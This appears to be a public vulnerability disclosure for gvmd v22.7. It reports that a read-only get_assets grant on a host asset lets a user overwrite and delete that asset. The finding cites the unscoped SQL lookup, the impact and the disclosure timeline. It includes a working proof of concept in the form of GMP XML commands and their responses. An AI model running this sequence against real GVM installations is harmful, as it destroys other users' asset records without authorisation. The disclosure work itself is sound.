https://github.com/greenbone/gvmd

# Finding: Permission-scope bypass in gvmd MODIFY_ASSET/DELETE_ASSET — read-only grant enables overwrite/deletion of host assets

version: v22.7

### Summary
`gvmd`'s `MODIFY_ASSET` and `DELETE_ASSET` GMP commands, for host resources, check only that the caller's role is permitted to use the command at all — they never verify that the caller holds a permission scoped to the *specific* resource being modified or deleted, nor that the permission held actually covers a write/delete action. As a result, any user who has been granted even the narrowest possible permission on a host asset — read-only `get_assets` — can overwrite its content and then permanently delete it, defeating the resource owner's own explicit, narrowly-scoped access-control decision.

### Details
`modify_asset` (`gvmd/src/manage_sql_assets.c:3268-3326`) and the "Host" branch of `delete_asset` (same file, lines 3604-3643) both call the global capability gate `acl_user_may("modify_asset")` / `acl_user_may("delete_asset")` and then resolve the caller-supplied `asset_id` via a raw, unscoped SQL lookup:
```c
/* modify_asset / delete_asset (Host branch), simplified */
acl_user_may ("modify_asset");   /* role-level: "can this role ever call this command" */
...
sql_int64 (&host, "SELECT id FROM hosts WHERE uuid = '%s'", quoted_asset_id);
/* no per-object ownership/permission check before acting on `host` */
```
This never calls the per-object, permission-checked resolver `find_resource_with_permission()` / `find_host_with_permission()`, defined unused at line ~3338 in the same file. The omission is demonstrable intra-function: `delete_asset`'s own "Host identifier" branch, a few lines above the vulnerable "Host" branch, correctly calls the permission-checked resolver before acting — the strictly more destructive "Host" branch (a cascading delete through `host_identifiers`, `host_oss`, `host_max_severities`, `host_details`) does not.
Practically, this means the only thing standing between any user and full write/delete control of another user's host asset is whether that user holds *any* permission grant on the resource — including one explicitly scoped to read-only `get_assets`, the standard "share this with a colleague" action.

### PoC
Using two independently created accounts (real `CREATE_USER` GMP command, standard "User" role):
```
# Alice creates a host asset
<create_asset><asset><type>host</type><name>10.10.10.77</name>
  <comment>Alice-private-secret-host</comment></asset></create_asset>
-> 201, asset id "3e2fff0c-f187-47d1-b9bc-54697412f63f"
# Alice grants Bob READ-ONLY access only
<create_permission>
  <name>get_assets</name>
  <resource id="3e2fff0c-f187-47d1-b9bc-54697412f63f"><type>host</type></resource>
  <subject id="<bob-user-id>"><type>user</type></subject>
</create_permission>
-> 201, permission id "6f5a618b-42f0-41f9-9e1e-dca9589a8dd2"
# Bob legitimately observes the UUID via the granted read access
<get_assets type="host"/>   (as bob)
-> includes <asset id="3e2fff0c-...f63f">...<owner><name>alice</name></owner>...
# Bob overwrites the asset despite holding only a read-only grant
<modify_asset asset_id="3e2fff0c-...f63f">
  <comment>PWNED-BY-BOB-VIA-READONLY-GRANT</comment>
</modify_asset>
-> 200 OK
# Bob permanently deletes it
<delete_asset asset_id="3e2fff0c-...f63f"/>
-> 200 OK
# Confirmed from Alice's own session: resource is gone
<get_assets type="host" asset_id="3e2fff0c-...f63f"/>   (as alice)
-> 404 NotFound
<get_permissions permission_id="6f5a618b-...8dd2"/>   (as alice)
-> <resource id="3e2fff0c-...f63f"><type>host</type><deleted>1</deleted></resource>
```

### Impact
Any user who has ever been granted any permission on a host asset — including the narrowest, read-only `get_assets` grant used for routine collaboration/sharing — can overwrite its content and permanently destroy it, along with all cascading host-identifier, OS-fingerprint, max-severity, and detail records. This defeats the principle that a read-only grant should never enable a write or delete action, and gives any collaborator on a shared GVM instance the ability to silently corrupt or destroy other users' asset inventories with no confirmation step and no recovery path observed.

### Disclosure
 - 24 June 2026 - reported via email
 - 25 June 2026 - vendor confirmed and asked for credit details
 - 25 June 2026 - responded with details
 - 29 December 2026 - no response, disclosed


<img width="560" height="892" alt="image" src="https://github.com/user-attachments/assets/4bc9c878-6fdd-4d0d-839f-cbf01a9265b8" />
